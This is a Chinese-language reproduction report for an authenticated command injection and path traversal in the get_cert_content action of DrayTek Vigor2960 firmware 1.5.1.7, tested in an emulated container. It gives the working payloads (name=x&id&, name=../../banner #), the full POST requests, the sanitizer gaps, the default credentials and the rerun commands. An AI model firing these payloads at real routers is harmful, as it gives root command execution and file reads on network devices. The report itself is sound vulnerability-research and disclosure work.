# VULN-cert-content-injection —— DrayTek Vigor2960 1.5.1.7 `get_cert_content` 的 `name` 参数命令注入 + 路径穿越（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=get_cert_content` 处理（handler vaddr 0x24ee4；权限门 0x1e0d4 要求管理员会话）。读 `name`、`type`、`status`，把 `name` 未加引号、未规范化地拼进 shell 命令：
  - `type == "trustca"` → `cat /etc/ipsec.d/cacerts/%s.crt | grep "BEGIN CERTIFICATE" -A 50`
  - 其他 → `cat /etc/ipsec.d/certs/%s.crt | grep "BEGIN CERTIFICATE" -A 50`
  经 popen（vaddr 0x16e64）执行，stdout 原样打印到 HTTP 响应体
- 触发机理：共享清洗函数 0xac80 只把 `; % \` | > 空格 ' " $ TAB LF CR` 换成 `+`，**单个 `&`、`#`、`/`、`.` 原样保留**；命令里 `%s` 不在引号内
  - `name=x&id&` → 单个 `&` 是 shell 分隔符，`id` 被执行，输出 `uid=0(root) gid=0(root)` 直接进响应体
  - `name=../../banner #` → 相对路径逃出证书目录，`#` 把追加的 `.crt` 和后缀管道注释掉，返回任意可读文件（这里是 `/etc/banner`，与容器内文件逐字节比对一致）
- 可观察现象（对照 → 触发）：
  - 对照：`name=test&type=trustca` → HTTP 500（lighttpd 错误页，因为无命令输出）或 200/0B，正文无 `uid=`、无 marker
  - 上下文：同一 payload 不带会话 → HTTP 200 `{"response": {"status": -10, ...}}`（认证门生效）
  - 触发 1（命令注入）：`name=x&id&`、`type=trustca` → HTTP 200，正文 `uid=0(root) gid=0(root)`
  - 触发 2（路径穿越，固件文件）：`name=../../banner #`、`type=x` → HTTP 200，363 字节，与容器 `/fw/etc/banner`（364 字节，CGI 去掉末尾换行）逐字节一致（sha256 `ecc5b64b217d0088...`）
  - 触发 3（路径穿越，本次运行 marker）：`name=../../rv_w1_cert_target.txt #`、`type=x` → HTTP 200，正文就是 PoC 通过 `docker exec` 写进 `/etc` 的 marker，内含本次 `REPRO_NONCE`
- 证据（本目录）：
  - `evidence/VULN-cert-content-injection.pcap` —— 92 帧真实 dumpcap 抓包（sha256 `e30f0fca83445f920d082fd5eec900af3eb5d4f6cd25c80ff71dc296c69b86af`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-cert-content-injection.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；同一 payload 无会话返回 `status -10`
- PoC 需要的容器内前置（`docker exec` 自备，幂等）：
  - 写 `/fw/etc/rv_w1_cert_target.txt`（内容 `RVCERT-<REPRO_NONCE>-target`），作为本次运行的路径穿越目标
  - 读取 `/fw/etc/banner` 原始字节，用来做触发 2 的逐字节比对
- 路径穿越依赖「空格 + `#`」把拼在 `%s` 后面的 `.crt` 与 `| grep ...` 注释掉；没有 `#` 时追加的 `.crt` 后缀会导致文件找不到（`name=../../banner` 无输出）
- CGI 返回的正文会去掉目标文件的末尾换行（`/fw/etc/banner` 364 字节 → 响应 363 字节），比对时两端一起去掉末尾 `\n`
- 仿真里 popen 输出偶尔为空（HTTP 500 或 200/0B，qemu-user 时序）；PoC 对三个触发请求各做最多 3 次重试，取首次满足判据的响应（报告中已如实记录）
- 明确规定不覆盖：真机；`type`/`status` 的其他分支（`.pem`、`status=Requesting`，静态上同一 `%s` 未引号）；写文件/提权/持久化（清洗函数把 `>` 换掉，本参数没有写原语）；`<` 重定向只做静态判断未在本次动态验证

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon，也不改任何 UCI 配置

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-cert-content-injection.py" \
     --target http://127.0.0.1:18096 --cve VULN-cert-content-injection \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-cert-content-injection.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-cert-content-injection.pcap`，92 帧，15 kB，sha256 `e30f0fca83445f920d082fd5eec900af3eb5d4f6cd25c80ff71dc296c69b86af`
- 本次运行 nonce：`RV-0f37b70dd5a3233500a5e104`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:00:59Z`，stopped_at=`2026-12-22T04:01:03Z`，tag=`rv-VULN-cert-content-injection-1797912059-2440757`
- 复核：`capinfos evidence/VULN-cert-content-injection.pcap`；`grep -a 'RV-0f37b70dd5a3233500a5e104' evidence/VULN-cert-content-injection.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，7 个 POST + 7 个响应；后 4 个带会话 Cookie）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=get_cert_content&name=test&type=trustca&status=x&rtick=...`（对照） | 38 | 500，369 B（无命令输出 → lighttpd 错误页） |
| 48 | `action=get_cert_content&name=x%26id%26&type=trustca&status=x`，**无**会话（上下文） | 50 | 200，83 B `{"response": {"status": -10, ...}}` |
| 60 | `action=get_cert_content&name=x%26id%26&type=trustca&status=x&rtick=...`（触发 1） | 62 | 200，23 B `uid=0(root) gid=0(root)` |
| 72 | `action=get_cert_content&name=..%2F..%2Fbanner+%23&type=x&status=x&rtick=...`（触发 2） | 74 | 200，363 B = `/etc/banner` |
| 86 | `action=get_cert_content&name=..%2F..%2Frv_w1_cert_target.txt+%23&type=x&status=x&rtick=...`（触发 3） | 88 | 200，41 B `RVCERT-RV-0f37b70dd5a3233500a5e104-target` |

### 5.2 关键响应 / 日志

- 对照（`name=test`）：HTTP 500，369 字节 lighttpd 错误页，正文无 `uid=`；本次运行无命令输出
- 上下文（`name=x&id&`，无 Cookie）：HTTP 200，83 字节 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}` —— 认证门在注入前拒绝
- 触发 1（`name=x&id&`，带会话）：HTTP 200，23 字节 `uid=0(root) gid=0(root)` —— `id` 的输出，证书查看器自身不会产生
- 触发 2（`name=../../banner #`，带会话）：HTTP 200，363 字节，与容器 `/fw/etc/banner`（sha256 `4f43860b1e2abebb79da62c0bdaa113c742fa063c394d544dc0b9e0761cf62e9`，364 字节，CGI 去掉末尾 `\n`）逐字节一致
- 触发 3（`name=../../rv_w1_cert_target.txt #`，带会话）：HTTP 200，41 字节，正文 `RVCERT-RV-0f37b70dd5a3233500a5e104-target` —— PoC 写进 `/etc` 的 marker，含本次 nonce
- PoC 每次请求都带 `X-Repro-Nonce: RV-0f37b70dd5a3233500a5e104`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 | `get_cert_content name=test type=trustca` | 无命令输出、无 marker | 500，369 B；无 `uid=` |
| 上下文 | `name=x&id&` 无 Cookie | 认证拒绝，无命令输出 | 200，`status: -10` |
| 触发 1 | `name=x&id&` type=trustca（带会话） | 执行 `id` 并回显 root | 200，23 B `uid=0(root) gid=0(root)` |
| 触发 2 | `name=../../banner #` type=x（带会话） | 返回 `/etc/banner` 字节 | 200，363 B，与容器文件一致 |
| 触发 3 | `name=../../rv_w1_cert_target.txt #` type=x（带会话） | 返回含 nonce 的 `/etc` marker | 200，41 B，正文含 `RV-0f37b70dd5a3233500a5e104` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 需要管理员会话（PR:H）；未测低权限会话（operator/user）是否可调该 action
- 只动态验证了 `name`；`type`/`status` 只作为分支选择器使用，`.pem` 分支（`status=Requesting`）未动态测试
- 命令注入只跑 `id`；路径穿越只读固件文件 `/etc/banner` 和 PoC 自己放进 `/etc` 的 marker（未读敏感文件，未写入/删除任何文件）
- `>` 被清洗函数替换，未找到写文件原语；`<` 重定向只在 hunt 阶段静态/半动态观察，本次未再验证
- 仿真里该 action 的 popen 输出偶尔为空（HTTP 500 或 200/0B），PoC 对三个触发各重试最多 3 次（同请求），本次运行 trigger 1/2/3 均首次即成功
- `evidence/VULN-cert-content-injection.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真），以及 `/etc/banner` 正文
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-cert-content-injection.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x24ee4；清洗函数 0xac80；popen 包装 0x16e64；命令模板 rodata vaddr 0x388ac / 0x388f0 / 0x38930；权限门 0x1e0d4。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关 prior art：无同名 action 的公告；Vigor2960 相近公告为其他 action（app_guest_export、check_file_exist、apmcfg upload）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')；CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
